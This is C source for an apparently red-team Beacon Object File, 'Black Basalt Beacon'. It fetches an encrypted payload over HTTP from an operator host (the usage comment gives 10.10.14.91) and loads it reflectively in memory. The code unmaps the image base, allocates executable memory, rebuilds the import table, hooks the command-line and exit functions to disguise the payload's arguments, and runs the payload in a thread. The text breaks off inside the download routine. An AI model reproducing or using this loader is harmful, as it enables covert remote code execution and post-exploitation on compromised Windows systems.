/*
	This file is part of Black Basalt Beacon.

	Black Basalt Beacon Object file prot is not free software: 
	you can't redistribute it and/or modify
	it under the terms of our private License as published by
	the LazyOwn RedTeam, either version 1 of the License, or
	(at your option) any later version.

	Black Basalt Beacon BOF LazyLoader is distributed in the hope that it will be useful,
	but WITHOUT ANY WARRANTY; without even the implied warranty of
	MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
	License for more details.

	You should have received a copy of the icense
	along with Black Basalt Beacon BOF LazyLoader.  If not, see <https://lazyown.ct.ws/>.

	Copyright (c) LazyOwn RedTeam 2025. All rights reserved.
*/
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include "beacon.h"
//=================================
// Ejemplo de uso: bof:http://10.10.14.91/loader.x64.o 10.10.14.91:80 cipher.bin key.bin
//=================================
// ================================
// IMPORTS DIRECTOS
// ================================
extern PVOID __imp_LoadLibraryA;
extern PVOID __imp_GetProcAddress;

// ================================
// TIPOS MANUALES
// ================================
typedef struct {
    LPVOID data;
    size_t len;
} DATA;

typedef struct _BASE_RELOCATION_ENTRY {
    WORD Offset : 12;
    WORD Type : 4;
} BASE_RELOCATION_ENTRY;

typedef LONG NTSTATUS;
#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) ((NTSTATUS)(Status) >= 0)
#endif

#define NtCurrentProcess() ((HANDLE)(LONG_PTR)-1)

typedef struct _MODULEINFO {
    LPVOID lpBaseOfDll;
    DWORD SizeOfImage;
    LPVOID EntryPoint;
} MODULEINFO, *LPMODULEINFO;

typedef ULONG_PTR HCRYPTPROV;
typedef ULONG_PTR HCRYPTHASH;
typedef ULONG_PTR HCRYPTKEY;
typedef void* HINTERNET;
typedef WORD ALG_ID;
typedef WORD INTERNET_PORT;

#define PROV_RSA_AES 24
#define CRYPT_VERIFYCONTEXT 0xF0000000
#define CALG_SHA_256 0x0000800C
#define CALG_AES_256 0x00006610

#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY 0
#define WINHTTP_NO_PROXY_NAME NULL
#define WINHTTP_NO_PROXY_BYPASS NULL
#define WINHTTP_NO_REFERER NULL
#define WINHTTP_DEFAULT_ACCEPT_TYPES NULL
#define WINHTTP_NO_ADDITIONAL_HEADERS NULL
#define WINHTTP_NO_REQUEST_DATA NULL

// ================================
// VARIABLES GLOBALES
// ================================
BOOL hijackCmdline = FALSE;
char* sz_masqCmd_Ansi = NULL;
wchar_t* sz_masqCmd_Widh = NULL;
wchar_t** poi_masqArgvW = NULL;
char** poi_masqArgvA = NULL;
int int_masqCmd_Argc = 0;
static void ParseArgs(const char* args, int alen, char* host, int* port, char* pe, char* key);

// ================================
// FUNCIONES AUXILIARES 
// ================================
static int my_stricmp(const char *s1, const char *s2) {
    char c1, c2;
    while (*s1 && *s2) {
        c1 = (*s1 >= 'A' && *s1 <= 'Z') ? (*s1 + 32) : *s1;
        c2 = (*s2 >= 'A' && *s2 <= 'Z') ? (*s2 + 32) : *s2;
        if (c1 != c2) break;
        s1++; s2++;
    }
    c1 = (*s1 >= 'A' && *s1 <= 'Z') ? (*s1 + 32) : *s1;
    c2 = (*s2 >= 'A' && *s2 <= 'Z') ? (*s2 + 32) : *s2;
    return (int)c1 - (int)c2;
}

static void* my_memcpy(void* dst, const void* src, size_t len) {
    char* d = (char*)dst;
    const char* s = (const char*)src;
    while (len--) *d++ = *s++;
    return dst;
}


static void my_strcpy(char* dst, const char* src) {
    while (*src) *dst++ = *src++;
    *dst = '\0';
}

static int my_atoi(const char* str) {
    int result = 0;
    while (*str >= '0' && *str <= '9') {
        result = result * 10 + (*str - '0');
        str++;
    }
    return result;
}

static void ParseArgs(const char* args, int alen,
                      char* host, int* port, char* pe, char* key)
{
    char buf[256] = {0};
    if (alen >= sizeof(buf)) alen = sizeof(buf)-1;
    my_memcpy(buf, args, alen);
    buf[alen] = 0;

    BeaconPrintf(CALLBACK_OUTPUT, "[ParseArgs] raw=%s\n", buf);

    int i = 0, h = 0, p = 0, f1 = 0, f2 = 0;

    // ---- IP ----
    while (buf[i] && buf[i] != ':' && h < 63) host[h++] = buf[i++];
    host[h] = 0;
    if (buf[i] != ':') return;
    i++;                       // salta ':'

    // ---- PORT ----
    while (buf[i] && buf[i] != '/' && p < 63) {
        if (buf[i] < '0' || buf[i] > '9') return;
        *port = *port * 10 + (buf[i++] - '0');
    }
    if (buf[i] != '/') return;
    i++;                       // salta '/'

    // ---- PE ----
    f1 = 0;
    while (buf[i] && buf[i] != '/' && f1 < 63) pe[f1++] = buf[i++];
    pe[f1] = 0;
    if (buf[i] != '/') return;
    i++;                       // salta '/'

    // ---- KEY ----
    f2 = 0;
    while (buf[i] && f2 < 63) key[f2++] = buf[i++];
    key[f2] = 0;

    BeaconPrintf(CALLBACK_OUTPUT, "[ParseArgs] ok  -> %s:%d/%s/%s\n", host, *port, pe, key);
}

// ================================
// HOOKS
// ================================
LPWSTR hookGetCommandLineW() { return sz_masqCmd_Widh; }
LPSTR hookGetCommandLineA() { return sz_masqCmd_Ansi; }
char*** __cdecl hook__p___argv(void) { return &poi_masqArgvA; }
wchar_t*** __cdecl hook__p___wargv(void) { return &poi_masqArgvW; }
int* __cdecl hook__p___argc(void) { return &int_masqCmd_Argc; }

int hook__wgetmainargs(int* _Argc, wchar_t*** _Argv, wchar_t*** _Env, int _useless_, void* _useless) {
    *_Argc = int_masqCmd_Argc;
    *_Argv = poi_masqArgvW;
    return 0;
}

int hook__getmainargs(int* _Argc, char*** _Argv, char*** _Env, int _useless_, void* _useless) {
    *_Argc = int_masqCmd_Argc;
    *_Argv = poi_masqArgvA;
    return 0;
}

int __cdecl hookexit(int status) {
    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;
    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    if (!hKernel32) return 0;
    typedef void (WINAPI *pExitThread)(DWORD);
    pExitThread pExitThread_fn = (pExitThread)pGetProcAddress(hKernel32, "ExitThread");
    if (pExitThread_fn) pExitThread_fn(0);
    return 0;
}

void __stdcall hookExitProcess(UINT statuscode) {
    hookexit(0);
}

// ================================
// MASCARADA
// ================================
void masqueradeCmdline() {
    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    if (!hKernel32) return;

    typedef int (WINAPI *pMultiByteToWideChar)(UINT, DWORD, LPCSTR, int, LPWSTR, int);
    typedef HLOCAL (WINAPI *pLocalAlloc)(UINT, SIZE_T);
    typedef HLOCAL (WINAPI *pLocalFree)(HLOCAL);
    typedef int (WINAPI *pWideCharToMultiByte)(UINT, DWORD, LPCWSTR, int, LPSTR, int, LPCSTR, LPSTR*);

    pMultiByteToWideChar pMultiByteToWideChar_fn = (pMultiByteToWideChar)pGetProcAddress(hKernel32, "MultiByteToWideChar");
    pLocalAlloc pLocalAlloc_fn = (pLocalAlloc)pGetProcAddress(hKernel32, "LocalAlloc");
    pLocalFree pLocalFree_fn = (pLocalFree)pGetProcAddress(hKernel32, "LocalFree");
    pWideCharToMultiByte pWideCharToMultiByte_fn = (pWideCharToMultiByte)pGetProcAddress(hKernel32, "WideCharToMultiByte");

    if (!pMultiByteToWideChar_fn || !pLocalAlloc_fn || !pLocalFree_fn || !pWideCharToMultiByte_fn) return;

    // Resolver VirtualAlloc/Free
    typedef LPVOID (WINAPI *pVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL (WINAPI *pVirtualFree)(LPVOID, SIZE_T, DWORD);
    pVirtualAlloc pVirtualAlloc_fn = (pVirtualAlloc)pGetProcAddress(hKernel32, "VirtualAlloc");
    pVirtualFree pVirtualFree_fn = (pVirtualFree)pGetProcAddress(hKernel32, "VirtualFree");
    if (!pVirtualAlloc_fn || !pVirtualFree_fn) return;

    int required_size = pMultiByteToWideChar_fn(CP_UTF8, 0, sz_masqCmd_Ansi, -1, NULL, 0);
    if (required_size <= 0) return;

    sz_masqCmd_Widh = (wchar_t*)pVirtualAlloc_fn(NULL, (required_size + 1) * sizeof(wchar_t), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!sz_masqCmd_Widh) return;

    if (pMultiByteToWideChar_fn(CP_UTF8, 0, sz_masqCmd_Ansi, -1, sz_masqCmd_Widh, required_size) == 0) {
        pVirtualFree_fn(sz_masqCmd_Widh, 0, MEM_RELEASE);
        sz_masqCmd_Widh = NULL;
        return;
    }

    HMODULE hShell32 = pLoadLibraryA("shell32.dll");
    if (!hShell32) {
        pVirtualFree_fn(sz_masqCmd_Widh, 0, MEM_RELEASE);
        return;
    }

    typedef LPWSTR* (WINAPI *pCommandLineToArgvW)(LPCWSTR, int*);
    pCommandLineToArgvW pCommandLineToArgvW_fn = (pCommandLineToArgvW)pGetProcAddress(hShell32, "CommandLineToArgvW");
    if (!pCommandLineToArgvW_fn) {
        pVirtualFree_fn(sz_masqCmd_Widh, 0, MEM_RELEASE);
        return;
    }

    poi_masqArgvW = pCommandLineToArgvW_fn(sz_masqCmd_Widh, &int_masqCmd_Argc);
    if (!poi_masqArgvW) {
        pVirtualFree_fn(sz_masqCmd_Widh, 0, MEM_RELEASE);
        return;
    }

    int retval;
    int memsize = int_masqCmd_Argc * sizeof(LPSTR);
    for (int i = 0; i < int_masqCmd_Argc; ++i) {
        retval = pWideCharToMultiByte_fn(CP_UTF8, 0, poi_masqArgvW[i], -1, NULL, 0, NULL, NULL);
        if (retval <= 0) {
            pLocalFree_fn(poi_masqArgvW);
            pVirtualFree_fn(sz_masqCmd_Widh, 0, MEM_RELEASE);
            return;
        }
        memsize += retval;
    }

    poi_masqArgvA = (LPSTR*)pLocalAlloc_fn(LMEM_FIXED, memsize);
    if (!poi_masqArgvA) {
        pLocalFree_fn(poi_masqArgvW);
        pVirtualFree_fn(sz_masqCmd_Widh, 0, MEM_RELEASE);
        return;
    }

    int bufLen = memsize - int_masqCmd_Argc * sizeof(LPSTR);
    LPSTR buffer = ((LPSTR)poi_masqArgvA) + int_masqCmd_Argc * sizeof(LPSTR);
    for (int i = 0; i < int_masqCmd_Argc; ++i) {
        retval = pWideCharToMultiByte_fn(CP_UTF8, 0, poi_masqArgvW[i], -1, buffer, bufLen, NULL, NULL);
        if (retval <= 0) {
            pLocalFree_fn(poi_masqArgvW);
            pLocalFree_fn(poi_masqArgvA);
            pVirtualFree_fn(sz_masqCmd_Widh, 0, MEM_RELEASE);
            return;
        }
        poi_masqArgvA[i] = buffer;
        buffer += retval;
        bufLen -= retval;
    }

    hijackCmdline = TRUE;
}

// ================================
// PE UTILS (SIN CAMBIOS NECESARIOS)
// ================================
char* GetNTHeaders(char* pe_buffer) {
    if (!pe_buffer) return NULL;
    IMAGE_DOS_HEADER* idh = (IMAGE_DOS_HEADER*)pe_buffer;
    if (idh->e_magic != IMAGE_DOS_SIGNATURE) return NULL;
    const LONG kMaxOffset = 1024;
    LONG pe_offset = idh->e_lfanew;
    if (pe_offset > kMaxOffset) return NULL;
    IMAGE_NT_HEADERS32* inh = (IMAGE_NT_HEADERS32*)(pe_buffer + pe_offset);
    if (inh->Signature != IMAGE_NT_SIGNATURE) return NULL;
    return (char*)inh;
}

IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id) {
    if (dir_id >= IMAGE_NUMBEROF_DIRECTORY_ENTRIES) return NULL;
    char* nt_headers = GetNTHeaders((char*)pe_buffer);
    if (!nt_headers) return NULL;
    IMAGE_NT_HEADERS* nt_header = (IMAGE_NT_HEADERS*)nt_headers;
    IMAGE_DATA_DIRECTORY* peDir = &(nt_header->OptionalHeader.DataDirectory[dir_id]);
    if (peDir->VirtualAddress == 0) return NULL;
    return peDir;
}

BOOL RepairIAT(PVOID modulePtr) {
    IMAGE_DATA_DIRECTORY* importsDir = GetPEDirectory(modulePtr, IMAGE_DIRECTORY_ENTRY_IMPORT);
    if (!importsDir) return FALSE;

    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    size_t maxSize = importsDir->Size;
    size_t impAddr = importsDir->VirtualAddress;
    IMAGE_IMPORT_DESCRIPTOR* lib_desc = NULL;
    size_t parsedSize = 0;

    for (; parsedSize < maxSize; parsedSize += sizeof(IMAGE_IMPORT_DESCRIPTOR)) {
        lib_desc = (IMAGE_IMPORT_DESCRIPTOR*)((char*)modulePtr + impAddr + parsedSize);
        if (lib_desc->OriginalFirstThunk == 0 && lib_desc->FirstThunk == 0) break;
        LPSTR lib_name = (LPSTR)((char*)modulePtr + lib_desc->Name);
        if (!lib_name) continue;

        size_t call_via = lib_desc->FirstThunk;
        size_t thunk_addr = lib_desc->OriginalFirstThunk ? lib_desc->OriginalFirstThunk : lib_desc->FirstThunk;
        if (!thunk_addr) continue;

        size_t offsetField = 0;
        size_t offsetThunk = 0;

        while (1) {
            IMAGE_THUNK_DATA* fieldThunk = (IMAGE_THUNK_DATA*)((char*)modulePtr + call_via + offsetField);
            IMAGE_THUNK_DATA* orginThunk = (IMAGE_THUNK_DATA*)((char*)modulePtr + thunk_addr + offsetThunk);

            if (orginThunk->u1.AddressOfData == 0) break;

            if (IMAGE_SNAP_BY_ORDINAL(orginThunk->u1.Ordinal)) {
                FARPROC addr = (FARPROC)pGetProcAddress((HMODULE)pLoadLibraryA(lib_name), (LPCSTR)IMAGE_ORDINAL(orginThunk->u1.Ordinal));
                fieldThunk->u1.Function = (ULONG_PTR)addr;
            } else {
                PIMAGE_IMPORT_BY_NAME by_name = (PIMAGE_IMPORT_BY_NAME)((char*)modulePtr + orginThunk->u1.AddressOfData);
                if (!by_name) break;
                LPSTR func_name = (LPSTR)by_name->Name;
                if (!func_name) break;

                FARPROC addr = (FARPROC)pGetProcAddress((HMODULE)pLoadLibraryA(lib_name), func_name);

                if (hijackCmdline && my_stricmp(func_name, "GetCommandLineA") == 0) {
                    fieldThunk->u1.Function = (ULONG_PTR)hookGetCommandLineA;
                } else if (hijackCmdline && my_stricmp(func_name, "GetCommandLineW") == 0) {
                    fieldThunk->u1.Function = (ULONG_PTR)hookGetCommandLineW;
                } else if (hijackCmdline && my_stricmp(func_name, "__wgetmainargs") == 0) {
                    fieldThunk->u1.Function = (ULONG_PTR)hook__wgetmainargs;
                } else if (hijackCmdline && my_stricmp(func_name, "__getmainargs") == 0) {
                    fieldThunk->u1.Function = (ULONG_PTR)hook__getmainargs;
                } else if (hijackCmdline && my_stricmp(func_name, "__p___argv") == 0) {
                    fieldThunk->u1.Function = (ULONG_PTR)hook__p___argv;
                } else if (hijackCmdline && my_stricmp(func_name, "__p___wargv") == 0) {
                    fieldThunk->u1.Function = (ULONG_PTR)hook__p___wargv;
                } else if (hijackCmdline && my_stricmp(func_name, "__p___argc") == 0) {
                    fieldThunk->u1.Function = (ULONG_PTR)hook__p___argc;
                } else if (hijackCmdline && (
                    my_stricmp(func_name, "exit") == 0 ||
                    my_stricmp(func_name, "_Exit") == 0 ||
                    my_stricmp(func_name, "_exit") == 0 ||
                    my_stricmp(func_name, "quick_exit") == 0)) {
                    fieldThunk->u1.Function = (ULONG_PTR)hookexit;
                } else if (hijackCmdline && my_stricmp(func_name, "ExitProcess") == 0) {
                    fieldThunk->u1.Function = (ULONG_PTR)hookExitProcess;
                } else {
                    fieldThunk->u1.Function = (ULONG_PTR)addr;
                }
            }

            if (fieldThunk->u1.Function == 0) break;

            offsetField += sizeof(IMAGE_THUNK_DATA);
            offsetThunk += sizeof(IMAGE_THUNK_DATA);
        }
    }
    return TRUE;
}

DWORD WINAPI RunPE(LPVOID lpParameter) {
    void (*entryPoint)() = (void(*)())lpParameter;
    entryPoint();
    return 0;
}

void PELoader(char* data, DWORD datasize) {
    if (!data || datasize == 0) return;

    masqueradeCmdline();

    IMAGE_NT_HEADERS* ntHeader = (IMAGE_NT_HEADERS*)GetNTHeaders(data);
    if (!ntHeader) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Invalid PE header\n");
        return;
    }

    IMAGE_DATA_DIRECTORY* relocDir = GetPEDirectory(data, IMAGE_DIRECTORY_ENTRY_BASERELOC);
    LPVOID preferAddr = (LPVOID)ntHeader->OptionalHeader.ImageBase;

    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    HMODULE hNtdll = pLoadLibraryA("ntdll.dll");
    if (hNtdll) {
        typedef NTSTATUS (NTAPI *NtUnmapViewOfSection_t)(HANDLE, PVOID);
        NtUnmapViewOfSection_t NtUnmapViewOfSection = (NtUnmapViewOfSection_t)pGetProcAddress(hNtdll, "NtUnmapViewOfSection");
        if (NtUnmapViewOfSection) {
            NtUnmapViewOfSection(NtCurrentProcess(), preferAddr);
        }
    }

    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    typedef LPVOID (WINAPI *pVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL (WINAPI *pVirtualFree)(LPVOID, SIZE_T, DWORD);
    typedef HANDLE (WINAPI *pCreateThread)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
    typedef DWORD (WINAPI *pWaitForSingleObject)(HANDLE, DWORD);
    typedef BOOL (WINAPI *pCloseHandle)(HANDLE);

    pVirtualAlloc pVirtualAlloc_fn = (pVirtualAlloc)pGetProcAddress(hKernel32, "VirtualAlloc");
    pVirtualFree pVirtualFree_fn = (pVirtualFree)pGetProcAddress(hKernel32, "VirtualFree");
    pCreateThread pCreateThread_fn = (pCreateThread)pGetProcAddress(hKernel32, "CreateThread");
    pWaitForSingleObject pWaitForSingleObject_fn = (pWaitForSingleObject)pGetProcAddress(hKernel32, "WaitForSingleObject");
    pCloseHandle pCloseHandle_fn = (pCloseHandle)pGetProcAddress(hKernel32, "CloseHandle");

    if (!pVirtualAlloc_fn || !pVirtualFree_fn || !pCreateThread_fn || !pWaitForSingleObject_fn || !pCloseHandle_fn) {
        BeaconPrintf(CALLBACK_ERROR, "[-] No se pudieron resolver funciones de kernel32\n");
        return;
    }

    BYTE* pImageBase = (BYTE*)pVirtualAlloc_fn(preferAddr, ntHeader->OptionalHeader.SizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!pImageBase && relocDir) {
        pImageBase = (BYTE*)pVirtualAlloc_fn(NULL, ntHeader->OptionalHeader.SizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    }
    if (!pImageBase) {
        BeaconPrintf(CALLBACK_ERROR, "[-] VirtualAlloc failed\n");
        return;
    }

    ntHeader->OptionalHeader.ImageBase = (ULONG_PTR)pImageBase;
    my_memcpy(pImageBase, data, ntHeader->OptionalHeader.SizeOfHeaders);

    IMAGE_SECTION_HEADER* SectionHeaderArr = (IMAGE_SECTION_HEADER*)((char*)ntHeader + sizeof(DWORD) + sizeof(IMAGE_FILE_HEADER) + ntHeader->FileHeader.SizeOfOptionalHeader);
    for (int i = 0; i < ntHeader->FileHeader.NumberOfSections; i++) {
        if (SectionHeaderArr[i].PointerToRawData + SectionHeaderArr[i].SizeOfRawData > datasize) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Section %d exceeds file bounds\n", i);
            pVirtualFree_fn(pImageBase, 0, MEM_RELEASE);
            return;
        }
        my_memcpy(pImageBase + SectionHeaderArr[i].VirtualAddress,
               data + SectionHeaderArr[i].PointerToRawData,
               SectionHeaderArr[i].SizeOfRawData);
    }

    if (!RepairIAT(pImageBase)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to repair IAT\n");
        pVirtualFree_fn(pImageBase, 0, MEM_RELEASE);
        return;
    }

    ULONG_PTR entryRVA = ntHeader->OptionalHeader.AddressOfEntryPoint;
    if (entryRVA == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[-] No entry point found\n");
        pVirtualFree_fn(pImageBase, 0, MEM_RELEASE);
        return;
    }

    ULONG_PTR entryPoint = (ULONG_PTR)pImageBase + entryRVA;
    BeaconPrintf(CALLBACK_OUTPUT, "[+] Starting PE at %p...\n", (void*)entryPoint);

    HANDLE hThread = pCreateThread_fn(NULL, 0, RunPE, (LPVOID)entryPoint, 0, NULL);
    if (hThread) {
        pWaitForSingleObject_fn(hThread, INFINITE);
        pCloseHandle_fn(hThread);
    } else {
        BeaconPrintf(CALLBACK_ERROR, "[-] CreateThread failed\n");
        void (*ep)() = (void(*)())entryPoint;
        ep();
    }
}

// ================================
// DESCARGA
// ================================
DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtualAlloc_fn)(LPVOID, SIZE_T, DWORD, DWORD),
             BOOL (WINAPI *pVirtualFree_fn)(LPVOID, SIZE_T, DWORD)) {
    DATA data = {0};
    unsigned char* buffer = NULL;
    size_t buffer_capacity = 0;
    size_t buffer_size = 0;

    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: Iniciando descarga...\n");

    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    if (!pLoadLibraryA || !pGetProcAddress) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: __imp_LoadLibraryA o __imp_GetProcAddress es NULL\n");
        return data;
    }

    HMODULE hWinHttp = pLoadLibraryA("winhttp.dll");
    if (!hWinHttp) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: LoadLibraryA('winhttp.dll') FAILED\n");
        return data;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: winhttp.dll cargado\n");

    // Resolver todas las funciones
    typedef HINTERNET (WINAPI *pWinHttpOpen)(LPCWSTR, DWORD, LPCWSTR, LPCWSTR, DWORD);
    typedef HINTERNET (WINAPI *pWinHttpConnect)(HINTERNET, LPCWSTR, WORD, DWORD);
    typedef HINTERNET (WINAPI *pWinHttpOpenRequest)(HINTERNET, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR*, DWORD);
    typedef BOOL (WINAPI *pWinHttpSendRequest)(HINTERNET, LPCWSTR, DWORD, LPVOID, DWORD, DWORD, DWORD_PTR);
    typedef BOOL (WINAPI *pWinHttpReceiveResponse)(HINTERNET, LPVOID);
    typedef BOOL (WINAPI *pWinHttpQueryDataAvailable)(HINTERNET, LPDWORD);
    typedef BOOL (WINAPI *pWinHttpReadData)(HINTERNET, LPVOID, DWORD, LPDWORD);
    typedef BOOL (WINAPI *pWinHttpCloseHandle)(HINTERNET);
    typedef BOOL (WINAPI *pWinHttpQueryHeaders)(HINTERNET, DWORD, LPCWSTR, LPVOID, LPDWORD, LPDWORD);

    pWinHttpOpen pWinHttpOpen_fn = (pWinHttpOpen)pGetProcAddress(hWinHttp, "WinHttpOpen");
    pWinHttpConnect pWinHttpConnect_fn = (pWinHttpConnect)pGetProcAddress(hWinHttp, "WinHttpConnect");
    pWinHttpOpenRequest pWinHttpOpenRequest_fn = (pWinHttpOpenRequest)pGetProcAddress(hWinHttp, "WinHttpOpenRequest");
    pWinHttpSendRequest pWinHttpSendRequest_fn = (pWinHttpSendRequest)pGetProcAddress(hWinHttp, "WinHttpSendRequest");
    pWinHttpReceiveResponse pWinHttpReceiveResponse_fn = (pWinHttpReceiveResponse)pGetProcAddress(hWinHttp, "WinHttpReceiveResponse");
    pWinHttpQueryDataAvailable pWinHttpQueryDataAvailable_fn = (pWinHttpQueryDataAvailable)pGetProcAddress(hWinHttp, "WinHttpQueryDataAvailable");
    pWinHttpReadData pWinHttpReadData_fn = (pWinHttpReadData)pGetProcAddress(hWinHttp, "WinHttpReadData");
    pWinHttpCloseHandle pWinHttpCloseHandle_fn = (pWinHttpCloseHandle)pGetProcAddress(hWinHttp, "WinHttpCloseHandle");
    pWinHttpQueryHeaders pWinHttpQueryHeaders_fn = (pWinHttpQueryHeaders)pGetProcAddress(hWinHttp, "WinHttpQueryHeaders");

    if (!pWinHttpOpen_fn || !pWinHttpConnect_fn || !pWinHttpOpenRequest_fn || !pWinHttpSendRequest_fn ||
        !pWinHttpReceiveResponse_fn || !pWinHttpQueryDataAvailable_fn || !pWinHttpReadData_fn || !pWinHttpCloseHandle_fn || !pWinHttpQueryHeaders_fn) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: No se pudieron resolver funciones de winhttp\n");
        goto cleanup_dll;
    }

    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    typedef int (WINAPI *pWideCharToMultiByte)(UINT, DWORD, LPCWSTR, int, LPSTR, int, LPCSTR, LPSTR*);
    pWideCharToMultiByte pWideCharToMultiByte_fn = NULL;
    if (hKernel32) {
        pWideCharToMultiByte_fn = (pWideCharToMultiByte)pGetProcAddress(hKernel32, "WideCharToMultiByte");
    }

    if (wresource && pWideCharToMultiByte_fn) {
        char resourceA[512] = {0};
        if (pWideCharToMultiByte_fn(CP_UTF8, 0, wresource, -1, resourceA, sizeof(resourceA)-1, NULL, NULL) > 0) {
            BeaconPrintf(CALLBACK_OUTPUT, "[*] Descargando: %s\n", resourceA);
        } else {
            BeaconPrintf(CALLBACK_OUTPUT, "[*] Descargando recurso (conversión fallida)\n");
        }
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[*] Descargando recurso (wresource nulo)\n");
    }

    // WinHttpOpen
    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: Llamando a WinHttpOpen...\n");
    HINTERNET hSession = pWinHttpOpen_fn(L"LazyOwn-Downloader/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: WinHttpOpen FAILED\n");
        goto cleanup_dll;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: WinHttpOpen OK\n");

    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: Llamando a WinHttpConnect...\n");
    HINTERNET hConnect = pWinHttpConnect_fn(hSession, whost, (WORD)port, 0);
    if (!hConnect) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: WinHttpConnect FAILED\n");
        pWinHttpCloseHandle_fn(hSession);
        goto cleanup_dll;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: WinHttpConnect OK\n");

    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: Llamando a WinHttpOpenRequest...\n");
    HINTERNET hRequest = pWinHttpOpenRequest_fn(hConnect, L"GET", wresource, NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, 0);
    if (!hRequest) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: WinHttpOpenRequest FAILED\n");
        pWinHttpCloseHandle_fn(hConnect);
        pWinHttpCloseHandle_fn(hSession);
        goto cleanup_dll;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: WinHttpOpenRequest OK\n");

    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: Llamando a WinHttpSendRequest...\n");
    if (!pWinHttpSendRequest_fn(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: WinHttpSendRequest FAILED\n");
        pWinHttpCloseHandle_fn(hRequest);
        pWinHttpCloseHandle_fn(hConnect);
        pWinHttpCloseHandle_fn(hSession);
        goto cleanup_dll;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: WinHttpSendRequest OK\n");

    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: Llamando a WinHttpReceiveResponse...\n");
    if (!pWinHttpReceiveResponse_fn(hRequest, NULL)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: WinHttpReceiveResponse FAILED\n");
        pWinHttpCloseHandle_fn(hRequest);
        pWinHttpCloseHandle_fn(hConnect);
        pWinHttpCloseHandle_fn(hSession);
        goto cleanup_dll;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: WinHttpReceiveResponse OK\n");

    DWORD dwStatus = 0;
    DWORD dwStatusSize = sizeof(DWORD);
    if (pWinHttpQueryHeaders_fn(hRequest, (DWORD)0x00000013 | (DWORD)0x20000000, NULL, &dwStatus, &dwStatusSize, NULL)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[*] HTTP status: %lu\n", dwStatus);
    }

    DWORD dwSize = 0;
    while (pWinHttpQueryDataAvailable_fn(hRequest, &dwSize) && dwSize > 0) {
        char* pszOutBuffer = (char*)pVirtualAlloc_fn(NULL, dwSize + 1, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
